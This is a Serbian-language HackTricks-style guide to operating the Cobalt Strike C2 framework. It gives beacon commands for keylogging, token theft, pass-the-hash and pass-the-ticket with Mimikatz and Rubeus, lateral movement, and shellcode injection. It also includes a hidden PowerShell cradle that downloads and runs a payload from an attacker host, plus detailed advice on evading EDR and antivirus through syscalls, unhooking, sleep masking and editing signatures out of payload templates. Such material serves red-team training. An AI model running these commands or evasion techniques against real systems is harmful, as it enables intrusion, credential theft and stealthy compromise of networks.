# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Slušaoci

### <span class="translation-source-anchor" id="c2-listeners"></span>C2 slušaoci

`Cobalt Strike -> Listeners -> Add/Edit` zatim možete da izaberete gde će slušati, koju vrstu beacon-a će koristiti (http, dns, smb...) i druga podešavanja.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Peer2Peer slušaoci

Beacon-i ovih slušalaca ne moraju direktno da komuniciraju sa C2 serverom; mogu da komuniciraju s njim preko drugih beacon-a.

`Cobalt Strike -> Listeners -> Add/Edit` zatim treba da izaberete TCP ili SMB beacon-e

* **TCP beacon će postaviti slušaoca na izabranom portu**. Da biste se povezali sa TCP beacon-om, upotrebite komandu `connect <ip> <port>` iz drugog beacon-a
* **SMB beacon će slušati na imenovanoj cevi sa izabranim imenom**. Da biste se povezali sa SMB beacon-om, treba da upotrebite komandu `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Generisanje payload-ova u fajlovima i njihovo hostovanje

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Generisanje payload-ova u fajlovima

`Attacks -> Packages ->`

* **`HTMLApplication`** za HTA fajlove
* **`MS Office Macro`** za Office dokument sa makroom
* **`Windows Executable`** za .exe, .dll ili servisni .exe
* **`Windows Executable (S)`** za **stageless** .exe, .dll ili servisni .exe (stageless je bolji od staged varijante, ima manje indikatora kompromitacije)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Generisanje i hostovanje payload-ova

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Ovo će generisati skriptu ili izvršni fajl za preuzimanje beacon-a sa Cobalt Strike-a u formatima kao što su: bitsadmin, exe, powershell i python

#### <span class="translation-source-anchor" id="host-payloads"></span>Hostovanje payload-ova

Ako već imate fajl koji želite da hostujete na veb-serveru, samo idite na `Attacks -> Web Drive-by -> Host File` i izaberite fajl za hostovanje i konfiguraciju veb-servera.

### <span class="translation-source-anchor" id="beacon-options"></span>Opcije beacon-a

<details>
<summary>Opcije i komande beacon-a</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Prilagođeni implanti / Linux Beaconi

- Prilagođeni agent treba samo da koristi Cobalt Strike Team Server HTTP/S protokol (podrazumevani malleable C2 profil) da bi se registrovao, redovno javljao i primao zadatke. Implementirajte iste URI-je, zaglavlja i kriptografiju metapodataka definisane u profilu kako biste koristili Cobalt Strike korisnički interfejs za zadavanje zadataka i prikaz rezultata.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor Script (npr. `CustomBeacon.cna`) može da objedini generisanje payloada za Beacon koji nije namenjen Windowsu, tako da operateri mogu da izaberu listener i generišu ELF payloadove direktno iz grafičkog interfejsa.
- Primeri Linux obrađivača zadataka dostupnih Team Serveru: `sleep`, `cd`, `pwd`, `shell` (izvršavanje proizvoljnih komandi), `ls`, `upload`, `download` i `exit`. Oni odgovaraju ID-jevima zadataka koje Team Server očekuje i moraju biti implementirani na serverskoj strani kako bi vraćali rezultate u odgovarajućem formatu.
- Podrška za BOF na Linuxu može se dodati učitavanjem Beacon Object Files unutar procesa pomoću [TrustedSec-ovog ELFLoadera](https://github.com/trustedsec/ELFLoader) (podržava i BOF-ove u stilu Outflank), što omogućava da se modularne aktivnosti nakon eksploatacije izvršavaju u kontekstu implanta i sa njegovim privilegijama, bez pokretanja novih procesa.<sup>[[2]](#references)[[3]](#references)</sup>
  Za ograničenja formata Linux loadera i granica procesa, uz zaseban primer zadavanja BOF zadataka, pogledajte [Formati Linux BOF loadera i granice procesa](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Ugradite SOCKS obrađivač u prilagođeni Beacon da biste zadržali iste mogućnosti pivotiranja kao kod Windows Beacona: kada operater pokrene `socks <port>`, implant treba da otvori lokalni proksi kako bi usmerio operaterove alate preko kompromitovanog Linux hosta ka internim mrežama.

## Opsec

### Execute-Assembly

**`execute-assembly`** koristi **pomoćni proces** i daljinsko ubrizgavanje u proces za izvršavanje navedenog programa. To je veoma upadljivo, jer se za ubrizgavanje u proces koriste određeni Win API-ji koje svaki EDR nadzire. Ipak, postoje prilagođeni alati koji mogu da učitaju nešto u istom procesu:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- U Cobalt Strikeu možete koristiti i BOF (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor skripta `https://github.com/outflanknl/HelpColor` napraviće komandu `helpx` u Cobalt Strikeu, koja će bojama označavati komande prema tome da li su BOF-ovi (zeleno), da li koriste Fork&Run ili sličan pristup (žuto), ili predstavljaju ProcessExecution, ubrizgavanje ili sličan postupak (crveno). To pomaže da se prepozna koje su komande manje upadljive.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Savremeno izvršavanje nakon eksploatacije unutar procesa

Novije verzije dodaju dve alternative za slučajeve kada je klasični COFF BOF previše ograničavajući:

- **Beacon Interpreter** kompajlira C na Team Serveru u međubajtkod i izvršava ga u virtuelnoj mašini ugrađenoj u Beacon. Bajtkod ostaje u obliku podataka, umesto da postane izvorni izvršni kod, čime se izbegavaju dodatno dodeljivanje izvršive memorije i promena dozvola iz RW u RX, koji su obično potrebni za učitavanje BOF-a. Skripte mogu da uvezu Beacon API i deklarišu prototipove za Dynamic Function Resolution (DFR) u stilu BOF-a.
- **BOF-PE** učitava kompletan EXE ili DLL u tekući Beacon. Ovaj format podržava uobičajene PE importe, obradu izuzetaka, naprednije mogućnosti C++-a i spoljne biblioteke, uz zadržavanje pristupa Beacon API-ju. Zahteva više resursa od malog COFF BOF-a, pa ga birajte samo kada je dodatno izvršno okruženje korisno.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Ovi mehanizmi smanjuju signale povezane sa učitavačem, ali ne i telemetriju koju proizvode radnje skripte ili pozivi Windows API-ja.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Ponašajte se kao korisnik

Možete da proverite događaje kao što su `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- Security EID 4624 - Proverite sva interaktivna prijavljivanja da biste utvrdili uobičajeno radno vreme.
- System EID 12,13 - Proverite učestalost gašenja, pokretanja i prelaska u stanje mirovanja.
- Security EID 4624/4625 - Proverite dolazne uspešne i neuspešne NTLM pokušaje prijavljivanja.
- Security EID 4648 - Ovaj događaj nastaje kada se za prijavljivanje koriste akreditivi u običnom tekstu. Ako ga je generisao proces, binarna datoteka potencijalno sadrži akreditive u običnom tekstu, u konfiguracionoj datoteci ili u samom kodu.

Kada koristite `jump` iz Cobalt Strike-a, bolje je da upotrebite metod `wmi_msbuild` kako bi novi proces izgledao legitimnije.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Koristite računarske naloge

Uobičajeno je da branioci proveravaju neobično ponašanje korisnika, a da **iz nadzora izuzimaju servisne naloge i računarske naloge kao što je `*$`**. Te naloge možete da koristite za lateralno kretanje ili eskalaciju privilegija.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Koristite payload-e bez faza

Payload-i bez faza stvaraju manje upadljivih signala od onih sa fazama jer ne moraju da preuzimaju drugu fazu sa C2 servera. To znači da nakon početnog povezivanja ne generišu dodatni mrežni saobraćaj, pa je manja verovatnoća da će ih otkriti odbrambeni sistemi zasnovani na nadzoru mreže.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Tokeni i skladište tokena

Budite oprezni pri krađi ili generisanju tokena, jer EDR može da popiše tokene niti i otkrije **token koji pripada drugom korisniku** ili čak token naloga SYSTEM unutar procesa.

Ovo omogućava čuvanje tokena **za svaki Beacon zasebno**, tako da isti token ne morate da kradete iznova i iznova. Korisno je za lateralno kretanje ili kada ukradeni token treba da upotrebite više puta:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Pri lateralnom kretanju obično je bolje **ukrasti token nego generisati novi** ili izvesti pass-the-hash napad.

### <span class="translation-source-anchor" id="guardrails"></span>Zaštitne mere

Cobalt Strike ima funkciju pod nazivom **Guardrails** koja pomaže da se spreči korišćenje određenih komandi ili radnji koje bi branioci mogli da otkriju. Guardrails može da se podesi tako da blokira određene komande, kao što su `make_token`, `jump`, `remote-exec` i druge koje se često koriste za lateralno kretanje ili eskalaciju privilegija.

Pored toga, repozitorijum [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) sadrži i neke provere i ideje koje možete da razmotrite pre izvršavanja payload-a.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Šifrovanje tiketa

U AD okruženju obratite pažnju na šifrovanje tiketa. Neki alati podrazumevano koriste RC4 šifrovanje za Kerberos tikete, koje je manje bezbedno od AES šifrovanja, dok će ažurna okruženja podrazumevano koristiti AES. To mogu da otkriju branioci koji nadziru upotrebu slabih algoritama šifrovanja.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Izbegavajte podrazumevane postavke

Kada koristite Cobalt Stricke, SMB cevi će se podrazumevano zvati `msagent_####` i `"status_####`. Promenite ta imena. Imena postojećih cevi u Cobal Strike-u možete da proverite komandom: `ls \\.\pipe\`

Pored toga, pri SSH sesijama se kreira cev pod nazivom `\\.\pipe\postex_ssh_####`. Promenite je pomoću `set ssh_pipename "<new_name>";`.

Takođe, pri napadima nakon eksploatacije cevi `\\.\pipe\postex_####` mogu da se izmene pomoću `set pipename "<new_name>"`.

U Cobalt Strike profilima možete da izmenite i sledeće:

- Izbegavanje korišćenja `rwx`
- Način rada ubacivanja u proces (koji će se API-ji koristiti) u bloku `process-inject {...}`
- Način rada mehanizma „fork and run“ u bloku `post-ex {…}`
- Trajanje mirovanja
- Maksimalnu veličinu binarnih datoteka koje se učitavaju u memoriju
- Zauzeće memorije i sadržaj DLL-a pomoću bloka `stage {...}`
- Mrežni saobraćaj

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask i BeaconGate

Sleepmask menja Beacon i njemu pridružene alokacije na heap-u dok je neaktivan, a zatim ih vraća radi izvršavanja zadataka. Aktuelna izdanja imaju podrazumevanu implementaciju namenjenu izbegavanju detekcije, ali prilagođeni Sleepmask BOF-ovi ostaju korisni kada se zahtevi u pogledu rasporeda memorije, alokacija ili steka poziva razlikuju. Od verzije 4.13, podrazumevani Sleepmask takođe lažira povratnu adresu za API-je čiji se pozivi prosleđuju preko BeaconGate-a.<sup>[[8]](#references)</sup>

**BeaconGate** proširuje ovaj pristup izvan `Sleep`: izabrani WinAPI pozivi predstavljaju se kao strukture `FUNCTION_CALL` i prosleđuju Sleepmask BOF-u, koji može da maskira Beacon tokom izvršavanja poziva. Profil može da obuhvati grupu (`Comms`, `Core`, `Cleanup` ili `All`) ili samo pojedinačne API-je:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Za API naveden pod `beacon_gate`, gate ima prednost nad `syscall_method`; API-ji koji nisu navedeni i dalje mogu da koriste konfigurisani metod sistemskih poziva. `beacon_gate disable` i `beacon_gate enable` uključuju i isključuju ovu funkciju tokom rada. Nemojte uključivati `All` bez provere: komande kao što je `ps` uzastopno pozivaju `OpenProcess`/`CloseHandle` i mogu izazvati nagli porast opterećenja procesora kada se Beacon maskira i demaskira pri svakom pozivu. Sleepmask-VS obezbeđuje simulirano stanje Beacon-a i Sleepmask-a za otklanjanje grešaka u prilagođenim gate-ovima, bez potrebe da ih više puta testirate kroz aktivni implant.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Bučno ubrizgavanje u procese

Ubrizgavanje koda u proces obično je veoma upadljivo, zato što **uobičajeni procesi po pravilu ne obavljaju ovu radnju i zato što su načini za njeno izvođenje veoma ograničeni**. Zbog toga sistemi za detekciju zasnovanu na ponašanju mogu da ga otkriju. Osim toga, mogu da ga otkriju i EDR sistemi koji pretražuju mrežu u potrazi za **nitima koje sadrže kod koji se ne nalazi na disku** (mada je to uobičajeno kod procesa kao što su pregledači koji koriste JIT). Primer: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | odnosi PID-a i PPID-a

Pri pokretanju novog procesa važno je **održati uobičajen odnos roditeljskog i podređenog procesa** kako bi se izbeglo otkrivanje. Ako svchost.exec pokreće iexplorer.exe, to će izgledati sumnjivo, jer svchost.exe nije roditeljski proces za iexplorer.exe u uobičajenom Windows okruženju.

Kada se u Cobalt Strike-u pokrene novi Beacon, podrazumevano se pravi proces koji koristi **`rundll32.exe`** da bi pokrenuo novi listener. To nije naročito prikriveno i EDR sistemi ga lako mogu otkriti. Pored toga, `rundll32.exe` se pokreće bez argumenata, što ga čini još sumnjivijim.

Sledećom komandom u Cobalt Strike-u možete odrediti drugi proces za pokretanje novog Beacon-a, čime se smanjuje verovatnoća da će biti otkriven:

```bash
spawnto x86 svchost.exe
```

Ovo podešavanje možete promeniti i u profilu: **`spawnto_x86` and `spawnto_x64`**.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Prosleđivanje napadačevog saobraćaja preko proksija

Napadači će ponekad morati da pokreću alate lokalno, čak i na Linux mašinama, i da usmere saobraćaj žrtava do tih alata (npr. radi NTLM relay napada).

Pored toga, pri izvođenju pass-the.hash ili pass-the-ticket napada, za napadača je ponekad manje upadljivo da **doda taj hash ili ticket u sopstveni LSASS proces** lokalno, a zatim odatle nastavi pivotiranje, umesto da menja LSASS proces na mašini žrtve.

Ipak, morate biti **oprezni sa saobraćajem koji se generiše**, jer vaš backdoor proces može slati neuobičajen saobraćaj (Kerberos?). Zato biste mogli da pivotirate u proces pregledača (mada biste mogli biti otkriveni pri ubacivanju koda u proces, pa razmislite o manje upadljivom načinu da to uradite).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Izbegavanje antivirusnog softvera

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Zaobilaženje AV/AMSI/ETW zaštite

Pogledajte stranicu:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Obično u `/opt/cobaltstrike/artifact-kit` možete pronaći kod i unapred kompajlirane šablone (u `/src-common`) za payload-e koje će Cobalt Strike koristiti za generisanje binarnih beacon-a.

Pomoću [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) možete na generisanom backdoor-u (ili samo na kompajliranom šablonu) pronaći šta aktivira Defender. To je obično neki string. Zato možete jednostavno izmeniti kod koji generiše backdoor tako da se taj string ne pojavi u konačnoj binarnoj datoteci.

Nakon izmene koda, samo pokrenite `./build.sh` iz istog direktorijuma i kopirajte fasciklu `dist-pipe/` na Windows klijent u `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Ne zaboravite da učitate agresivnu skriptu `dist-pipe\artifact.cna` kako biste naložili Cobalt Strike-u da koristi resurse sa diska koje želimo, a ne one koji su već učitani.

#### Resource Kit

Fascikla ResourceKit sadrži šablone za payload-ove Cobalt Strike-a zasnovane na skriptama, uključujući PowerShell, VBA i HTA.

Pomoću [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) i tih šablona možete da otkrijete šta Defender-u (u ovom slučaju AMSI-ju) smeta i da to izmenite:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Izmenom detektovanih linija može se napraviti šablon koji neće biti otkriven.

Ne zaboravite da učitate agresivnu skriptu `ResourceKit\resources.cna` kako biste naznačili Cobalt Strike-u da koristi resurse sa diska koje želimo, a ne one koji su već učitani.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Presretanje funkcija | Sistemski pozivi

Presretanje funkcija je veoma čest način na koji EDR rešenja otkrivaju zlonamerne aktivnosti. Cobalt Strike vam omogućava da zaobiđete ova presretanja korišćenjem **sistemskih poziva** umesto standardnih Windows API poziva, pomoću podešavanja **`None`**; možete i da koristite verziju funkcije `Nt*` uz podešavanje **`Direct`**, ili da jednostavno preskočite funkciju `Nt*` pomoću opcije **`Indirect`** u prilagodljivom profilu. U zavisnosti od sistema, jedna opcija može biti manje uočljiva od druge.

Ovo se može podesiti u profilu ili pomoću komande **`syscall-method`**

 Međutim, i to može biti upadljivo.

Još jedna opcija koju Cobalt Strike pruža za zaobilaženje presretanja funkcija jeste uklanjanje tih presretanja pomoću alata [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Možete i da proverite koje su funkcije presretnute pomoću alata [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) ili [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Razne Cobalt Strike komande</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Cobalt Strike Linux Beacon (PoC prilagođenog implanta)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader i Linux BOF-ovi](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix šablon za BOF](https://github.com/outflanknl/nix_bof_template)
- [4] [Unit42 analiza šifrovanja Cobalt Strike metapodataka](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [SANS ISC dnevnik o Cobalt Strike saobraćaju](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Izgubljeno u prevodu](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Kroz BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
